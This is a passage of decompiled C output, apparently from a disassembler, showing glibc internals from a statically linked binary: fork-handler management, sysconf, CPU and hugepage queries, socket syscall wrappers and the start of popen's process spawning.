    cVar3 = __libc_dynarray_emplace_enlarge(&fork_handlers,&DAT_004b3ab8,0x28);
    if (cVar3 == '\0') {
      if (DAT_004b3ab0 != &DAT_004b3ab8) {
        free(DAT_004b3ab0);
      }
      DAT_004b3ab0 = &DAT_004b3ab8;
      fork_handlers = _DAT_00486100;
      DAT_004b3aa8 = _UNK_00486108;
      goto LAB_0041f100;
    }
    puVar5 = (undefined8 *)(DAT_004b3ab0 + fork_handlers * 0x28);
  }
  lVar2 = fork_handler_counter;
  fork_handlers = fork_handlers + 1;
  if (puVar5 != (undefined8 *)0x0) {
    *puVar5 = param_1;
    puVar5[1] = param_2;
    puVar5[2] = param_3;
    puVar5[3] = param_4;
    lVar4 = lVar2 + 1;
    if (lVar2 == -1) {
      __libc_fatal("fork handler counter overflow");
    }
    fork_handler_counter = lVar4;
    puVar5[4] = lVar4;
    iVar1 = atfork_lock;
    LOCK();
    atfork_lock = 0;
    UNLOCK();
    if (1 < iVar1) {
      __lll_lock_wake_private(&atfork_lock);
    }
    return 0;
  }
LAB_0041f100:
  iVar1 = atfork_lock;
  LOCK();
  atfork_lock = 0;
  UNLOCK();
  if (1 < iVar1) {
    __lll_lock_wake_private(&atfork_lock);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 0041f170 ----

void __unregister_atfork(long param_1)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  int iVar4;
  undefined8 *puVar5;
  ulong uVar6;
  long lVar7;
  long lVar8;
  bool bVar9;
  
  LOCK();
  bVar9 = atfork_lock == 0;
  if (bVar9) {
    atfork_lock = 1;
  }
  UNLOCK();
  if (!bVar9) {
    __lll_lock_wait_private(&atfork_lock);
  }
  lVar8 = fork_handlers;
  if (fork_handlers != 0) {
    lVar7 = 0;
    puVar5 = DAT_004b3ab0;
    do {
      if (param_1 == puVar5[3]) {
        puVar1 = DAT_004b3ab0 + fork_handlers * 5;
        puVar3 = puVar5;
        while (puVar5 = puVar5 + 5, puVar5 != puVar1) {
          if (puVar5[3] != param_1) {
            uVar2 = puVar5[1];
            *puVar3 = *puVar5;
            puVar3[1] = uVar2;
            uVar2 = puVar5[3];
            puVar3[2] = puVar5[2];
            puVar3[3] = uVar2;
            puVar3[4] = puVar5[4];
            puVar3 = puVar3 + 5;
          }
        }
        if (puVar1 != puVar3) {
          bVar9 = false;
          uVar6 = 0;
          do {
            if (lVar8 != 0) {
              lVar8 = lVar8 + -1;
              bVar9 = true;
            }
            uVar6 = uVar6 + 1;
          } while (uVar6 < (ulong)(((long)puVar1 - (long)puVar3 >> 3) * -0x3333333333333333));
          if (bVar9) {
            fork_handlers = lVar8;
          }
        }
        break;
      }
      lVar7 = lVar7 + 1;
      puVar5 = puVar5 + 5;
    } while (fork_handlers != lVar7);
  }
  iVar4 = atfork_lock;
  LOCK();
  atfork_lock = 0;
  UNLOCK();
  if (1 < iVar4) {
    __lll_lock_wake_private(&atfork_lock);
    return;
  }
  return;
}

// ---- __run_prefork_handlers @ 0041f2c0 ----

undefined8 __run_prefork_handlers(char param_1)

{
  ulong uVar1;
  int iVar2;
  undefined8 uVar3;
  ulong *puVar4;
  undefined8 *extraout_RDX;
  undefined8 *puVar5;
  ulong uVar6;
  ulong uVar7;
  ulong unaff_R14;
  ulong uVar8;
  bool bVar9;
  
  if (param_1 != '\0') goto LAB_0041f370;
  do {
    uVar3 = fork_handler_counter;
    if (fork_handlers == 0) {
      return uVar3;
    }
    uVar6 = fork_handlers - 1;
    uVar7 = fork_handlers;
    uVar8 = fork_handlers;
    if (fork_handlers <= uVar6) goto LAB_0041f3b0;
LAB_0041f307:
    puVar5 = (undefined8 *)(DAT_004b3ab0 + uVar6 * 0x28);
    unaff_R14 = puVar5[4];
    if ((code *)*puVar5 != (code *)0x0) {
      if (param_1 != '\0') goto LAB_0041f3c0;
      (*(code *)*puVar5)();
      uVar7 = fork_handlers;
    }
LAB_0041f338:
    puVar4 = (ulong *)(DAT_004b3ab0 + -0x30 + uVar8 * 0x28);
    while( true ) {
      uVar8 = uVar6;
      if (uVar8 == 0) {
        return uVar3;
      }
      if (uVar7 <= uVar8 - 1) break;
      uVar1 = *puVar4;
      puVar4 = puVar4 + -5;
      uVar6 = uVar8 - 1;
      if (uVar1 < unaff_R14) goto LAB_0041f3a0;
    }
    __libc_dynarray_at_failure();
LAB_0041f370:
    LOCK();
    bVar9 = atfork_lock == 0;
    if (bVar9) {
      atfork_lock = 1;
    }
    UNLOCK();
    if (!bVar9) {
      __lll_lock_wait_private(&atfork_lock);
    }
  } while( true );
LAB_0041f3a0:
  uVar6 = uVar8 - 1;
  if (uVar7 <= uVar6) {
LAB_0041f3b0:
    __libc_dynarray_at_failure(uVar7,uVar6);
    puVar5 = extraout_RDX;
LAB_0041f3c0:
    iVar2 = atfork_lock;
    LOCK();
    atfork_lock = 0;
    UNLOCK();
    if (iVar2 < 2) {
      (*(code *)*puVar5)();
    }
    else {
      __lll_lock_wake_private(&atfork_lock);
      (*(code *)*puVar5)();
    }
    LOCK();
    bVar9 = atfork_lock == 0;
    if (bVar9) {
      atfork_lock = 1;
    }
    UNLOCK();
    uVar7 = fork_handlers;
    if (!bVar9) {
      __lll_lock_wait_private(&atfork_lock);
      uVar7 = fork_handlers;
    }
    goto LAB_0041f338;
  }
  goto LAB_0041f307;
}

// ---- __run_postfork_handlers @ 0041f430 ----

void __run_postfork_handlers(int param_1,ulong param_2,ulong param_3)

{
  long lVar1;
  ulong uVar2;
  code *pcVar3;
  int iVar4;
  ulong *puVar5;
  char cVar6;
  uint uVar7;
  long lVar9;
  ulong uVar10;
  byte bVar11;
  long lVar12;
  bool bVar13;
  ulong uVar8;
  
  uVar8 = param_2 & 0xffffffff;
  cVar6 = (char)uVar8;
  uVar10 = 0;
  lVar9 = DAT_004b3ab0;
  if (fork_handlers != 0) {
LAB_0041f45f:
    cVar6 = (char)uVar8;
    lVar12 = uVar10 * 0x28;
    lVar1 = lVar9 + lVar12;
    uVar2 = *(ulong *)(lVar1 + 0x20);
    if (uVar2 <= param_3) {
      if ((char)param_2 != '\0') goto LAB_0041f4b8;
      if (param_1 == 1) {
        pcVar3 = *(code **)(lVar1 + 0x10);
      }
      else {
        if (param_1 != 2) goto LAB_0041f491;
        pcVar3 = *(code **)(lVar1 + 8);
      }
      if (pcVar3 != (code *)0x0) {
        (*pcVar3)();
        param_2 = param_2 & 0xff;
        uVar8 = uVar8 & 0xffffffff;
        if (fork_handlers <= uVar10) goto LAB_0041f4fe;
        goto LAB_0041f56d;
      }
LAB_0041f491:
      uVar10 = uVar10 + 1;
      do {
        cVar6 = (char)uVar8;
        if (fork_handlers <= uVar10) break;
        if (uVar10 < fork_handlers) goto LAB_0041f45f;
        param_2 = uVar10;
        __libc_dynarray_at_failure();
LAB_0041f4b8:
        iVar4 = atfork_lock;
        LOCK();
        atfork_lock = 0;
        UNLOCK();
        if (iVar4 < 2) {
          if (param_1 != 1) goto LAB_0041f4d3;
LAB_0041f5e0:
          bVar11 = (byte)param_2;
          uVar7 = (uint)uVar8;
          pcVar3 = *(code **)(lVar1 + 0x10);
joined_r0x0041f5e7:
          if (pcVar3 != (code *)0x0) {
            (*pcVar3)();
            param_2 = (ulong)bVar11;
            uVar8 = (ulong)uVar7;
          }
        }
        else {
          __lll_lock_wake_private(&atfork_lock);
          param_2 = param_2 & 0xff;
          uVar8 = uVar8 & 0xffffffff;
          if (param_1 == 1) goto LAB_0041f5e0;
LAB_0041f4d3:
          bVar11 = (byte)param_2;
          uVar7 = (uint)uVar8;
          if (param_1 == 2) {
            pcVar3 = *(code **)(lVar1 + 8);
            goto joined_r0x0041f5e7;
          }
        }
        LOCK();
        bVar13 = atfork_lock == 0;
        if (bVar13) {
          atfork_lock = 1;
        }
        UNLOCK();
        if (!bVar13) {
          __lll_lock_wait_private(&atfork_lock);
          uVar8 = uVar8 & 0xffffffff;
          param_2 = param_2 & 0xff;
        }
        if (uVar10 < fork_handlers) {
LAB_0041f56d:
          lVar9 = DAT_004b3ab0;
          if (*(ulong *)(DAT_004b3ab0 + 0x20 + lVar12) == uVar2) goto LAB_0041f491;
        }
        else {
LAB_0041f4fe:
          cVar6 = (char)uVar8;
          if (fork_handlers == 0) break;
        }
        cVar6 = (char)uVar8;
        puVar5 = (ulong *)(DAT_004b3ab0 + 0x20);
        uVar10 = 0;
        while (lVar9 = DAT_004b3ab0, *puVar5 <= uVar2) {
          uVar10 = uVar10 + 1;
          puVar5 = puVar5 + 5;
          if (fork_handlers <= uVar10) goto LAB_0041f580;
        }
      } while( true );
    }
  }
LAB_0041f580:
  iVar4 = atfork_lock;
  if (cVar6 != '\0') {
    LOCK();
    atfork_lock = 0;
    UNLOCK();
    if (1 < iVar4) {
      __lll_lock_wake_private(&atfork_lock);
      return;
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 0041f680 ----
void __libc_atfork_freemem(void)

{
  int iVar1;
  bool bVar2;
  
  LOCK();
  bVar2 = atfork_lock == 0;
  if (bVar2) {
    atfork_lock = 1;
  }
  UNLOCK();
  if (!bVar2) {
    __lll_lock_wait_private(&atfork_lock);
  }
  if (DAT_004b3ab0 != &DAT_004b3ab8) {
    free(DAT_004b3ab0);
  }
  iVar1 = atfork_lock;
  DAT_004b3ab0 = &DAT_004b3ab8;
  fork_handlers = _DAT_004860f0;
  DAT_004b3aa8 = _UNK_004860f8;
  LOCK();
  atfork_lock = 0;
  UNLOCK();
  if (1 < iVar1) {
    __lll_lock_wake_private(&atfork_lock);
    return;
  }
  return;
}

// ---- sysconf @ 0041f890 ----
long sysconf(int __name)

{
  int iVar1;
  long lVar2;
  char *pcVar3;
  ulong uVar4;
  long in_FS_OFFSET;
  rlimit local_68;
  char local_58 [40];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  if (__name - 0xb9U < 0xf) {
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      lVar2 = __cache_sysconf(__name);
      return lVar2;
    }
    goto LAB_0041fe65;
  }
  pcVar3 = _dl_minsigstacksize;
  if (0x8b < __name) {
    if (__name == 0xf9) {
      if (_dl_minsigstacksize == (char *)0x0) {
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          __libc_assert_fail("GLRO(dl_minsigstacksize) != 0",
                             "../sysdeps/unix/sysv/linux/x86/../sysconf.c",0x57,"linux_sysconf");
        }
        goto LAB_0041fe65;
      }
    }
    else if (__name == 0xfa) {
      if (_dl_minsigstacksize == (char *)0x0) {
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          __libc_assert_fail("minsigstacksize != 0","../sysdeps/unix/sysv/linux/sysconf-sigstksz.h",
                             0x19,"sysconf_sigstksz");
        }
        goto LAB_0041fe65;
      }
      pcVar3 = (char *)((long)_dl_minsigstacksize * 4);
      if ((long)_dl_minsigstacksize < 0x800) {
        pcVar3 = (char *)0x2000;
      }
    }
    else {
      if (__name != 0x95) {
        if (0xaf < __name) {
          switch(__name) {
          case 0xb0:
          case 0xed:
switchD_0041fb50_caseD_7d:
            if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
              pcVar3 = "ILP32_OFF32";
LAB_0041fc4d:
              lVar2 = __sysconf_check_spec(pcVar3);
              return lVar2;
            }
            goto LAB_0041fe65;
          case 0xb1:
          case 0xee:
switchD_0041fb50_caseD_7e:
            if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) goto LAB_0041fe65;
            pcVar3 = "ILP32_OFFBIG";
            goto LAB_0041fc4d;
          case 0xb2:
          case 0xef:
            goto switchD_0041fb50_caseD_5b;
          case 0xb3:
          case 0xb5:
          case 0xb6:
          case 0xb7:
          case 0xb8:
          case 0xf0:
          case 0xf2:
          case 0xf3:
          case 0xf4:
          case 0xf5:
          case 0xf6:
            goto switchD_0041fb50_caseD_4c;
          case 0xb4:
switchD_0041fb50_caseD_6a:
            pcVar3 = (char *)0x40;
            goto LAB_0041f910;
          default:
            goto switchD_0041fa78_caseD_29;
          case 0xeb:
          case 0xec:
            goto switchD_0041fb50_caseD_4d;
          }
        }
LAB_0041fba0:
        uVar4 = 1L << ((char)__name + 0x81U & 0x3f);
        if ((uVar4 & 0x1ffdea3fffb82) != 0) goto switchD_0041fb50_caseD_4c;
        if ((uVar4 & 0x210c000460) == 0) {
          if ((uVar4 & 0x5000001d) == 0) goto switchD_0041fa78_caseD_29;
          goto switchD_0041fb50_caseD_5b;
        }
      }
switchD_0041fb50_caseD_4d:
      pcVar3 = (char *)0x31069;
    }
    goto LAB_0041f910;
  }
  if (0x89 < __name) goto switchD_0041fb50_caseD_4d;
  if (__name == 3) {
    iVar1 = __open64_nocancel("/proc/sys/kernel/ngroups_max",0x80000);
    if (iVar1 == -1) {
switchD_0041fa78_caseD_3:
      pcVar3 = (char *)0x10000;
    }
    else {
LAB_0041f9ec:
      do {
        lVar2 = __read_nocancel(iVar1,local_58,0x1f);
        if (lVar2 != -1) {
          __close_nocancel(iVar1);
          if (lVar2 < 1) goto LAB_0041fa61;
          local_58[lVar2] = '\0';
          pcVar3 = (char *)__isoc23_strtoll(local_58,&local_68,10);
          if (((char *)local_68.rlim_cur == local_58) ||
             ((*(char *)local_68.rlim_cur != '\0' && (*(char *)local_68.rlim_cur != '\n'))))
          goto LAB_0041fa61;
          goto LAB_0041f910;
        }
      } while (*(int *)(in_FS_OFFSET + -0x10) == 4);
      __close_nocancel(iVar1);
LAB_0041fa61:
      switch(__name) {
      case 1:
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          lVar2 = __get_child_max();
          return lVar2;
        }
        goto LAB_0041fe65;
      case 2:
        iVar1 = __getclktck();
        pcVar3 = (char *)(long)iVar1;
        break;
      case 3:
        goto switchD_0041fa78_caseD_3;
      case 4:
        iVar1 = getdtablesize();
        pcVar3 = (char *)(long)iVar1;
        break;
      case 5:
switchD_0041fb50_caseD_6c:
        pcVar3 = (char *)0x10;
        break;
      case 7:
      case 8:
switchD_0041fb50_caseD_5b:
        pcVar3 = (char *)0x1;
        break;
      case 9:
      case 10:
      case 0xb:
      case 0xc:
      case 0xd:
      case 0xe:
      case 0xf:
      case 0x10:
      case 0x11:
      case 0x12:
      case 0x13:
      case 0x14:
      case 0x15:
      case 0x16:
      case 0x1d:
        goto switchD_0041fb50_caseD_4d;
      case 0x19:
switchD_0041fb50_caseD_6d:
        pcVar3 = (char *)0x14;
        break;
      case 0x1a:
      case 0x21:
switchD_0041fb50_caseD_57:
        pcVar3 = (char *)0x7fffffff;
        break;
      case 0x1c:
        pcVar3 = (char *)0x8000;
        break;
      case 0x1e:
        iVar1 = getpagesize();
        pcVar3 = (char *)(long)iVar1;
        break;
      case 0x1f:
      case 0x2a:
switchD_0041fb50_caseD_48:
        pcVar3 = (char *)0x20;
        break;
      case 0x24:
      case 0x26:
        pcVar3 = (char *)0x63;
        break;
      case 0x25:
      case 0x2b:
      case 0x2d:
switchD_0041fb50_caseD_78:
        pcVar3 = (char *)0x800;
        break;
      case 0x27:
        pcVar3 = (char *)0x3e8;
        break;
      case 0x28:
switchD_0041fb50_caseD_73:
        pcVar3 = (char *)0xff;
        break;
      default:
switchD_0041fa78_caseD_29:
        *(undefined4 *)(in_FS_OFFSET + -0x10) = 0x16;
      case 0:
      case 6:
      case 0x17:
      case 0x18:
      case 0x1b:
      case 0x20:
      case 0x22:
      case 0x23:
switchD_0041fb50_caseD_4c:
        pcVar3 = (char *)0xffffffffffffffff;
        break;
      case 0x2c:
switchD_0041fb50_caseD_6e:
        pcVar3 = (char *)0x7fff;
      }
    }
    goto LAB_0041f910;
  }
  if (__name == 0x22) {
    iVar1 = getrlimit64(__RLIMIT_SIGPENDING,&local_68);
    pcVar3 = (char *)local_68.rlim_cur;
    if (iVar1 != 0) {
      iVar1 = __open64_nocancel("/proc/sys/kernel/rtsig-max",0x80000);
      if (iVar1 == -1) goto switchD_0041fb50_caseD_4c;
      goto LAB_0041f9ec;
    }
    goto LAB_0041f910;
  }
  if (__name == 0) {
    iVar1 = getrlimit64(RLIMIT_STACK,&local_68);
    pcVar3 = (char *)0x20000;
    if (((iVar1 == 0) && ((char *)0x7ffff < local_68.rlim_cur)) &&
       (pcVar3 = (char *)(local_68.rlim_cur >> 2),
       (char *)0x600000 < (char *)(local_68.rlim_cur >> 2))) {
      pcVar3 = (char *)0x600000;
    }
    goto LAB_0041f910;
  }
  if (0x7e < __name) goto LAB_0041fba0;
  if (__name < 0x47) {
    if (__name < 0x2e) {
      if (-1 < __name) goto LAB_0041fa61;
    }
    else {
      uVar4 = 1L << ((char)__name - 0x2eU & 0x3f);
      if ((uVar4 & 0x1fbf98) != 0) goto switchD_0041fb50_caseD_4c;
      if ((uVar4 & 0x600067) != 0) goto switchD_0041fb50_caseD_4d;
      pcVar3 = (char *)0x400;
      if ((uVar4 & 0x1804000) != 0) goto LAB_0041f910;
    }
    goto switchD_0041fa78_caseD_29;
  }
  switch(__name) {
  case 0x48:
  case 0x6b:
    goto switchD_0041fb50_caseD_48;
  case 0x49:
  case 0x5a:
    pcVar3 = (char *)0x4;
    break;
  case 0x4a:
    pcVar3 = (char *)0x400;
    break;
  case 0x4b:
    if (_dl_minsigstacksize == (char *)0x0) {
      if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
        __libc_assert_fail("pthread_stack_min != 0",
                           "../sysdeps/unix/sysv/linux/sysconf-pthread_stack_min.h",0x1a,
                           "__get_pthread_stack_min");
      }
      goto LAB_0041fe65;
    }
    if ((long)_dl_minsigstacksize < 0x4000) {
      pcVar3 = (char *)0x4000;
    }
    break;
  case 0x4c:
  case 0x5c:
  case 0x61:
  case 0x75:
    goto switchD_0041fb50_caseD_4c;
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
  case 0x5f:
  case 0x60:
    goto switchD_0041fb50_caseD_4d;
  case 0x53:
    iVar1 = get_nprocs_conf();
    pcVar3 = (char *)(long)iVar1;
    break;
  case 0x54:
    iVar1 = get_nprocs();
    pcVar3 = (char *)(long)iVar1;
    break;
  case 0x55:
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      lVar2 = get_phys_pages();
      return lVar2;
    }
    goto LAB_0041fe65;
  case 0x56:
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      lVar2 = get_avphys_pages();
      return lVar2;
    }
    goto LAB_0041fe65;
  case 0x57:
  case 0x68:
  case 0x79:
  case 0x7a:
  case 0x7b:
  case 0x7c:
    goto switchD_0041fb50_caseD_57;
  case 0x58:
    pcVar3 = (char *)0x2000;
    break;
  case 0x59:
    pcVar3 = (char *)0x2bc;
    break;
  case 0x5b:
  case 0x5d:
  case 0x5e:
  case 0x62:
  case 99:
  case 100:
    goto switchD_0041fb50_caseD_5b;
  case 0x65:
    pcVar3 = (char *)0x8;
    break;
  case 0x66:
  case 0x6f:
    pcVar3 = (char *)0x7f;
    break;
  case 0x67:
  case 0x70:
    pcVar3 = (char *)0xffffffffffffff80;
    break;
  case 0x69:
    pcVar3 = (char *)0xffffffff80000000;
    break;
  case 0x6a:
    goto switchD_0041fb50_caseD_6a;
  case 0x6c:
    goto switchD_0041fb50_caseD_6c;
  case 0x6d:
    goto switchD_0041fb50_caseD_6d;
  case 0x6e:
  case 0x71:
    goto switchD_0041fb50_caseD_6e;
  case 0x72:
    pcVar3 = (char *)0xffffffffffff8000;
    break;
  case 0x73:
    goto switchD_0041fb50_caseD_73;
  case 0x74:
    pcVar3 = (char *)0xffffffff;
    break;
  case 0x76:
    pcVar3 = (char *)0xffff;
    break;
  case 0x77:
    pcVar3 = (char *)0x1000;
    break;
  case 0x78:
    goto switchD_0041fb50_caseD_78;
  case 0x7d:
    goto switchD_0041fb50_caseD_7d;
  case 0x7e:
    goto switchD_0041fb50_caseD_7e;
  default:
    pcVar3 = (char *)0x100;
  }
LAB_0041f910:
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return (long)pcVar3;
  }
LAB_0041fe65:
  __stack_chk_fail();
}

// ---- get_nproc_stat @ 004207d0 ----

int get_nproc_stat(void)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  long in_FS_OFFSET;
  undefined1 *local_458;
  undefined1 *local_450;
  undefined1 local_448 [1024];
  undefined1 local_48 [8];
  long local_40;
  
  iVar3 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_458 = local_48;
  local_450 = local_48;
  iVar1 = __open64_nocancel("/proc/stat",0x80000);
  if (iVar1 != -1) {
    iVar3 = 0;
    while( true ) {
      pcVar2 = (char *)next_line(iVar1,local_448,&local_458,&local_450,local_48);
      if ((((pcVar2 == (char *)0x0) || (*pcVar2 != 'c')) || (pcVar2[1] != 'p')) ||
         (pcVar2[2] != 'u')) break;
      iVar3 = iVar3 + (uint)((int)pcVar2[3] - 0x30U < 10);
    }
    __close_nocancel(iVar1);
  }
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar3;
  }
  __stack_chk_fail();
}

// ---- __malloc_hugepage_config @ 00421180 ----

void __malloc_hugepage_config(ulong param_1,ulong *param_2,uint *param_3)

{
  int iVar1;
  int iVar2;
  long lVar3;
  char cVar4;
  char *pcVar5;
  long lVar6;
  ulong uVar7;
  char *pcVar8;
  long in_FS_OFFSET;
  char local_448 [1032];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *param_2 = 0;
  *param_3 = 0;
  if (param_1 == 0) {
    pcVar5 = (char *)0x0;
    iVar1 = __open64_nocancel("/proc/meminfo",0);
    if (iVar1 != -1) {
      while( true ) {
        lVar3 = __pread64_nocancel(iVar1,local_448,0x1ff,pcVar5);
        if (lVar3 < 0) break;
        local_448[lVar3] = '\0';
        pcVar8 = strstr(local_448,"Hugepagesize:");
        if (pcVar8 != (char *)0x0) {
          cVar4 = pcVar8[0xe];
          if (((byte)(cVar4 - 0x30U) < 10) || (cVar4 == ' ')) {
            pcVar8 = pcVar8 + 0xf;
            lVar3 = 0;
            do {
              if (cVar4 != ' ') {
                lVar3 = (long)(char)(cVar4 + -0x30) + lVar3 * 10;
              }
              while( true ) {
                cVar4 = *pcVar8;
                pcVar8 = pcVar8 + 1;
                if ((byte)(cVar4 - 0x30U) < 10) break;
                if (cVar4 != ' ') {
                  uVar7 = lVar3 << 10;
                  __close_nocancel(iVar1);
                  *param_2 = uVar7;
                  if (uVar7 != 0) {
                    iVar1 = 0;
                    for (; (uVar7 & 1) == 0; uVar7 = uVar7 >> 1 | 0x8000000000000000) {
                      iVar1 = iVar1 + 1;
                    }
                    *param_3 = iVar1 << 0x1a | 0x40000;
                  }
                  goto LAB_004212d0;
                }
              }
            } while( true );
          }
          break;
        }
        pcVar8 = rindex(local_448,10);
        if (pcVar8 == (char *)0x0) break;
        pcVar5 = pcVar8 + (long)(pcVar5 + (1 - (long)local_448));
      }
      __close_nocancel(iVar1);
    }
    *param_2 = 0;
  }
  else {
    iVar1 = __open64_nocancel("/sys/kernel/mm/hugepages",0x10000,0);
    if (iVar1 != -1) {
LAB_00421200:
      lVar3 = getdents64(iVar1,local_448,0x400);
      if (1 < lVar3 + 1U) {
        pcVar5 = local_448;
LAB_00421245:
        pcVar8 = pcVar5 + *(ushort *)(pcVar5 + 0x10);
        if (pcVar5[0x13] == '.') goto LAB_00421240;
        iVar2 = strncmp(pcVar5 + 0x13,"hugepages-",10);
        if ((iVar2 != 0) || (cVar4 = pcVar5[0x1d], 9 < (byte)(cVar4 - 0x30U))) goto LAB_00421240;
        lVar6 = 0;
        pcVar5 = pcVar5 + 0x1e;
        do {
          lVar6 = (long)(char)(cVar4 + -0x30) + lVar6 * 10;
          cVar4 = *pcVar5;
          pcVar5 = pcVar5 + 1;
        } while ((byte)(cVar4 - 0x30U) < 10);
        if (param_1 != lVar6 * 0x400) goto LAB_00421240;
        *param_2 = param_1;
        iVar2 = 0;
        for (; (param_1 & 1) == 0; param_1 = param_1 >> 1 | 0x8000000000000000) {
          iVar2 = iVar2 + 1;
        }
        *param_3 = iVar2 << 0x1a | 0x40000;
      }
      __close_nocancel(iVar1);
    }
  }
LAB_004212d0:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  __stack_chk_fail();
LAB_00421240:
  pcVar5 = pcVar8;
  if (pcVar8 == local_448 + lVar3) goto LAB_00421200;
  goto LAB_00421245;
}

// ---- connect @ 00421450 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = __syscall_cancel((long)__fd,__addr,__len,0,0,0,0x2a);
  return iVar1;
}

// ---- recvfrom @ 00421520 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel((long)__fd,__buf,__n,(long)__flags,__addr,__addr_len,0x2d);
  return sVar1;
}

// ---- sendto @ 00421560 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel((long)__fd,__buf,__n,(long)__flags,__addr,__addr_len,0x2c);
  return sVar1;
}

// ---- socket @ 004215b0 ----
int socket(int __domain,int __type,int __protocol)

{
  syscall();
  return 0x29;
}

// ---- check_one_fd @ 00424db0 ----

void check_one_fd(undefined8 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  __dev_t _Var3;
  long in_FS_OFFSET;
  stat sStack_a8;
  
  iVar1 = __fcntl64_nocancel(param_1,1);
  if ((iVar1 == -1) && (*(int *)(in_FS_OFFSET + -0x10) == 9)) {
    _Var3 = 0x103;
    pcVar2 = "/dev/null";
    if (param_2 != 0x20000) {
      _Var3 = 0x107;
      pcVar2 = "/dev/full";
    }
    iVar1 = __open64_nocancel(pcVar2,param_2,0);
    if (((((int)param_1 != iVar1) || (iVar1 = fstat((int)param_1,&sStack_a8), iVar1 != 0)) ||
        ((sStack_a8.st_mode & 0xf000) != 0x2000)) || (sStack_a8.st_rdev != _Var3)) {
      do {
      } while( true );
    }
  }
  return;
}

// ---- __getrandom_fork_subprocess @ 00425720 ----

void __getrandom_fork_subprocess(void)

{
  grnd_alloc = 0;
  return;
}

// ---- __isoc23_strtoumax @ 00425e20 ----

void __isoc23_strtoumax(void)

{
  ____strtoull_l_internal();
  return;
}

// ---- __isoc23_strtoull_l @ 00426370 ----

void __isoc23_strtoull_l(void)

{
  ____strtoull_l_internal();
  return;
}

// ---- _IO_proc_open @ 0042c1a0 ----

uint * _IO_proc_open(uint *param_1,undefined8 param_2,char *param_3)

{
  char cVar1;
  long lVar2;
  bool bVar3;
  int iVar4;
  uint *puVar5;
  int iVar6;
  uint uVar7;
  uint __fd;
  long in_FS_OFFSET;
  bool bVar8;
  uint local_118;
  uint local_114;
  code *local_f8;
  undefined8 local_f0;
  uint local_d0 [2];
  char *local_c8;
  undefined *puStack_c0;
  undefined *local_b8;
  undefined8 local_b0;
  undefined8 local_a8;
  posix_spawn_file_actions_t local_98;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  cVar1 = *param_3;
  if (cVar1 == '\0') {
LAB_0042c1f1:
    *(undefined4 *)(in_FS_OFFSET + -0x10) = 0x16;
  }
  else {
    bVar3 = false;
    uVar7 = 0;
    __fd = 0;
    do {
      param_3 = param_3 + 1;
      if (cVar1 == 'r') {
        __fd = 1;
      }
      else if (cVar1 == 'w') {
        uVar7 = 1;
      }
      else {
        if (cVar1 != 'e') goto LAB_0042c1f1;
        bVar3 = true;
      }
      cVar1 = *param_3;
    } while (cVar1 != '\0');
    if (__fd == uVar7) goto LAB_0042c1f1;
    if (param_1[0x1c] == 0xffffffff) {
      iVar6 = pipe2((int *)local_d0,0x80000);
      if (-1 < iVar6) {
        if (__fd != 0) {
          local_118 = 8;
        }
        else {
          local_118 = 4;
        }
        local_114 = (uint)(__fd == 0);
        posix_spawn_file_actions_init(&local_98);
        uVar7 = local_d0[(int)__fd];
        if (uVar7 == __fd) {
          uVar7 = fcntl(__fd,0x406,0);
          if (-1 < (int)uVar7) {
            __close_nocancel(local_d0[(int)__fd]);
            local_d0[(int)__fd] = uVar7;
            goto LAB_0042c2a5;
          }
        }
        else {
LAB_0042c2a5:
          iVar6 = posix_spawn_file_actions_adddup2(&local_98,uVar7,__fd);
          if (iVar6 == 0) {
            local_f0 = 0;
            local_f8 = unlock;
            __libc_cleanup_push_defer();
            lVar2 = *(long *)(in_FS_OFFSET + 0x10);
            puVar5 = proc_file_chain;
            if ((__libc_single_threaded == '\0') || (DAT_004b4658 != 0)) {
              if (lVar2 == DAT_004b4658) {
                DAT_004b4654 = DAT_004b4654 + 1;
                lVar2 = DAT_004b4658;
              }
              else {
                LOCK();
                bVar8 = proc_file_chain_lock == 0;
                if (bVar8) {
                  proc_file_chain_lock = 1;
                }
                UNLOCK();
                if (!bVar8) {
                  __lll_lock_wait_private(&proc_file_chain_lock);
                  puVar5 = proc_file_chain;
                }
              }
            }
            else {
              proc_file_chain_lock = 1;
            }
            for (; DAT_004b4658 = lVar2, puVar5 != (uint *)0x0; puVar5 = *(uint **)(puVar5 + 0x3a))
            {
              if ((__fd != puVar5[0x1c]) &&
                 (iVar6 = posix_spawn_file_actions_addclose(&local_98,puVar5[0x1c]), iVar6 != 0))
              goto LAB_0042c40f;
              lVar2 = DAT_004b4658;
            }
            local_a8 = 0;
            local_b8 = &DAT_0047fa21;
            puStack_c0 = &DAT_0047fa1e;
            local_c8 = PTR_DAT_004a9840;
            local_b0 = param_2;
            iVar6 = posix_spawn((pid_t *)(param_1 + 0x38),"/bin/sh",&local_98,
                                (posix_spawnattr_t *)0x0,&local_c8,environ);
